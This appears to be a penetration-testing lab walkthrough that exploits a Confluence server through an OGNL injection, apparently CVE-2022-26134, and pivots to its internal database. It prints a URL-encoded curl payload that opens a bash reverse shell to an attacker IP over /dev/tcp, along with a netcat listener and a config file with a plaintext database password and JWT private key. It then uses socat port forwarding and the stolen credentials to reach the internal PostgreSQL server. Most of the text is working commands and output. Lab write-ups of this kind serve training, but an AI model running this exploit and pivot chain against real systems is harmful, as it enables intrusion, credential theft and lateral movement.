### Rapid7 Payload:

`curl http://192.168.126.63:8090/%24%7Bnew%20javax.script.ScriptEngineManager%28%29.getEngineByName%28%22nashorn%22%29.eval%28%22new%20java.lang.ProcessBuilder%28%29.command%28%27bash%27%2C%27-c%27%2C%27bash%20-i%20%3E%26%20/dev/tcp/192.168.45.189/4444%200%3E%261%27%29.start%28%29%22%29%7D/
`

Use [CyberChef](https://gchq.github.io/CyberChef/) to URL decode the curl command above.

Run Netcat listener on Kali machine:

`nc -nvlp 4444`

Run the curl payload and get a reverse shell:

confluence@confluence01:/opt/atlassian/confluence/bin$ id
id
uid=1001(confluence) gid=1001(confluence) groups=1001(confluence)

Enumerate the confluence installation directory and find any configuration file like the one below.

[Confluence Home and other important directories](https://confluence.atlassian.com/doc/confluence-home-and-other-important-directories-590259707.html)

`confluence@confluence01:/opt/atlassian/confluence/bin$ cat /var/atlassian/application-data/confluence/confluence.cfg.xml
<sian/application-data/confluence/confluence.cfg.xml   
<?xml version="1.0" encoding="UTF-8"?>

<confluence-configuration>
  <setupStep>complete</setupStep>
  <setupType>custom</setupType>
  <buildNumber>8703</buildNumber>
  <properties>
    <property name="access.mode">READ_WRITE</property>
    <property name="admin.ui.allow.daily.backup.custom.location">false</property>
    <property name="admin.ui.allow.manual.backup.download">false</property>
    <property name="admin.ui.allow.site.support.email">false</property>
    <property name="atlassian.license.message">AAABmQ0ODAoPeNqFkk9vozAQxe/+FEi9dA9EBtr8kywtNaRNC2RbklV2lYtLJsEqMalt0tJPvwYSR a206s2esea99xtfTCS3UthbeGQ51+Nrb4w9iwZzy8Wui16g/g1S8VIQp4/xAA89z0G0FJplOmE7I FxokIIVPS7WldKSg/q53TFe9LJyh7JSbHrmKT8A0bIC9KuSWc4UBEwDaSRsPLIdjCKegVAQvu+5r M9NBzfNo14Ym7HfCKYgDyCnAblZ3l/ZD4M/V7Z7M5nbibNYoKITuWMqJzF9o5NJ9vE33eZ9z10WO l/Et4/35WOcCD9f+/mTfxtFs7eiXr6M+neDh3ALrzVdy0AJf0VWpAtnvDIKjacuYFo9q0zyvW6Yt RXj2rQFE9l/4rVzkmr3DHK2WSjDm9hOV001k83oDSsUnCCZdNE0SMPEjpyhWcnQGyJzI58rM7llg ivWGpkeoSEqoa185d+qHefP6z20u6WzOA6f6NSPTuhOn8FFAZxjmv1sigpMQOuy4WF1QH6sxlZ4Y EXVKqLzsePyD3Bw00kwLAIUD/v++WJ60P9dkGxYvI4p+h+Ka3sCFBvxkCWPaetLPFx1y3nbjsiLk awEX02jn</property>
    <property name="attachments.dir">${confluenceHome}/attachments</property>
    <property name="confluence.setup.server.id">BXJ4-K7Y4-2BFT-N1UU</property>
    <property name="confluence.webapp.context.path"></property>
    <property name="hibernate.c3p0.acquire_increment">1</property>
    <property name="hibernate.c3p0.idle_test_period">100</property>
    <property name="hibernate.c3p0.max_size">60</property>
    <property name="hibernate.c3p0.max_statements">0</property>
    <property name="hibernate.c3p0.min_size">20</property>
    <property name="hibernate.c3p0.timeout">30</property>
    <property name="hibernate.c3p0.validate">true</property>
    <property name="hibernate.connection.driver_class">org.postgresql.Driver</property>
    <property name="hibernate.connection.isolation">2</property>
    <property name="hibernate.connection.password">D@t4basePassw0rd!</property>
    <property name="hibernate.connection.url">jdbc:postgresql://10.4.126.215:5432/confluence</property>
    <property name="hibernate.connection.username">postgres</property>
    <property name="hibernate.database.lower_non_ascii_supported">true</property>
    <property name="hibernate.dialect">com.atlassian.confluence.impl.hibernate.dialect.PostgreSQLDialect</property>
    <property name="hibernate.setup">true</property>
    <property name="jwt.private.key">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</property>
    <property name="jwt.public.key">MIIBojANBgkqhkiG9w0BAQEFAAOCAY8AMIIBigKCAYEAnLM8hAlwhDjo4NF08TvomjBewWkWdoTPXc4uWdxfT1RhBN+dFYoTFsfuRJv30uuBjOVnVkAIkUwFfwUjXr4LOXlyYkKThvjO7pSrwxrOfZKk0OS0vfX2bRzgXHoUtL8/gWLsNzSDxt7EtDRRU1g2jqAeYYBAxSMvpYLFuQHN4ebuNrzyTpZBJoKkIJBOIUcHDuWerYBJYXPE/VicL79NGSklUr1aPjvuVZy6Vjo3u+G0PP2Osa1Zpawt2FZ03thseOjD7d0oKvmz2clAXAAWJDB4ZEPMzNBKm3AsBb/bv89iFAgSLJ1GU+zpTxq38KNvGdGqrqh68LwLXqWe3NOD5fteOgQIlHOI+zO37TdXowZGk2hLzgaQNfzbYEefd8AXF1XbIRhO+6Ewvfgzf5J5iUxxm3+GKzUj4e7rusJfegT3L9Xu/GBHh8kQ/dEYyjOY3RVzw1GYkUr4FSOyHY5to6ReZ4BB6jAycPTM82GwpDTUXvY3xEV01jCCcSoLY5gzAgMBAAE=</property>
    <property name="lucene.index.dir">${localHome}/index</property>
    <property name="synchrony.encryption.disabled">true</property>
    <property name="synchrony.proxy.enabled">true</property>
    <property name="webwork.multipart.saveDir">${localHome}/temp</property>
  </properties>
</confluence-configuration>
`

From the output above, there are stored psql credentials. This can be used for psql connection from our Kali machine.

<-----SNIPPET----->
###     <property name="hibernate.connection.password">D@t4basePassw0rd!</property>
###     <property name="hibernate.connection.url">jdbc:postgresql://10.4.126.215:5432/confluence</property>
###     <property name="hibernate.connection.username">postgres</property>
<-----SNIPPET----->

Enumerating the network interfaces, there is an interface to another network where the psql DB is running:

`confluence@confluence01:/opt/atlassian/confluence/bin$ ip addr
ip addr
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
4: ens192: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc mq state UP group default qlen 1000
    link/ether 00:50:56:bf:b2:e1 brd ff:ff:ff:ff:ff:ff
    inet 192.168.126.63/24 brd 192.168.126.255 scope global ens192
       valid_lft forever preferred_lft forever
5: ens224: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc mq state UP group default qlen 1000
    link/ether 00:50:56:bf:bc:06 brd ff:ff:ff:ff:ff:ff
    inet 10.4.126.63/24 brd 10.4.126.255 scope global ens224
       valid_lft forever preferred_lft forever
`

Establish a Socat port forwarding on the confluence server since Socat is installed.

confluence@confluence01:/opt/atlassian/confluence/bin$ dpkg -l | grep -i socat   
dpkg: warning: failed to open configuration file '/root/.dpkg.cfg' for reading: Permission denied
ii  socat                                 1.7.3.3-2                         amd64        multipurpose relay for bidirectional data transfer


`confluence@confluence01:/opt/atlassian/confluence/bin$ socat -ddd TCP-LISTEN:2345,fork TCP:10.4.126.215:5432
<cat -ddd TCP-LISTEN:2345,fork TCP:10.4.126.215:5432   
2025/03/01 17:22:46 socat[3923] I socat by Gerhard Rieger and contributors - see www.dest-unreach.org
2025/03/01 17:22:46 socat[3923] I This product includes software developed by the OpenSSL Project for use in the OpenSSL Toolkit. (http://www.openssl.org/)
2025/03/01 17:22:46 socat[3923] I This product includes software written by Tim Hudson (tjh@cryptsoft.com)
2025/03/01 17:22:46 socat[3923] I setting option "fork" to 1
2025/03/01 17:22:46 socat[3923] I socket(2, 1, 6) -> 5
2025/03/01 17:22:46 socat[3923] I starting accept loop
2025/03/01 17:22:46 socat[3923] N listening on AF=2 0.0.0.0:2345
`

Test the connectivity from Kali machine using curl:

curl 192.168.126.63:2345

Success:

`
┌──(jigs㉿kali)-[~]
└─$ curl -v 192.168.126.63:2345
*   Trying 192.168.126.63:2345...
* Connected to 192.168.126.63 (192.168.126.63) port 2345
* using HTTP/1.x
> GET / HTTP/1.1
> Host: 192.168.126.63:2345
> User-Agent: curl/8.11.1
> Accept: */*
> 
* Request completely sent off
* Empty reply from server
* shutting down connection #0
curl: (52) Empty reply from server`

Connect to the confluence server using psql command with the psql credentials identified earlier:

`└─$ psql -h 192.168.126.63 -p 2345 -U postgres
Password for user postgres: 
psql (17.2 (Debian 17.2-1), server 12.12 (Ubuntu 12.12-0ubuntu0.20.04.1))
SSL connection (protocol: TLSv1.3, cipher: TLS_AES_256_GCM_SHA384, compression: off, ALPN: none)
Type "help" for help.

postgres=#
`

List all databases:

`postgres-# \l
                                                      List of databases
    Name    |  Owner   | Encoding | Locale Provider |   Collate   |    Ctype    | Locale | ICU Rules |   Access privileges   
------------+----------+----------+-----------------+-------------+-------------+--------+-----------+-----------------------
 confluence | postgres | UTF8     | libc            | en_US.UTF-8 | en_US.UTF-8 |        |           | 
 postgres   | postgres | UTF8     | libc            | en_US.UTF-8 | en_US.UTF-8 |        |           | 
 template0  | postgres | UTF8     | libc            | en_US.UTF-8 | en_US.UTF-8 |        |           | =c/postgres          +
            |          |          |                 |             |             |        |           | postgres=CTc/postgres
 template1  | postgres | UTF8     | libc            | en_US.UTF-8 | en_US.UTF-8 |        |           | =c/postgres          +
            |          |          |                 |             |             |        |           | postgres=CTc/postgres
(4 rows)

postgres-# 
`

Select the confluence database and enumerate:

`postgres-# \c confluence
psql (17.2 (Debian 17.2-1), server 12.12 (Ubuntu 12.12-0ubuntu0.20.04.1))
SSL connection (protocol: TLSv1.3, cipher: TLS_AES_256_GCM_SHA384, compression: off, ALPN: none)
You are now connected to database "confluence" as user "postgres".
confluence-# 
`

[Confluence Database documentation](https://confluence.atlassian.com/doc/confluence-data-model-127369837.html)
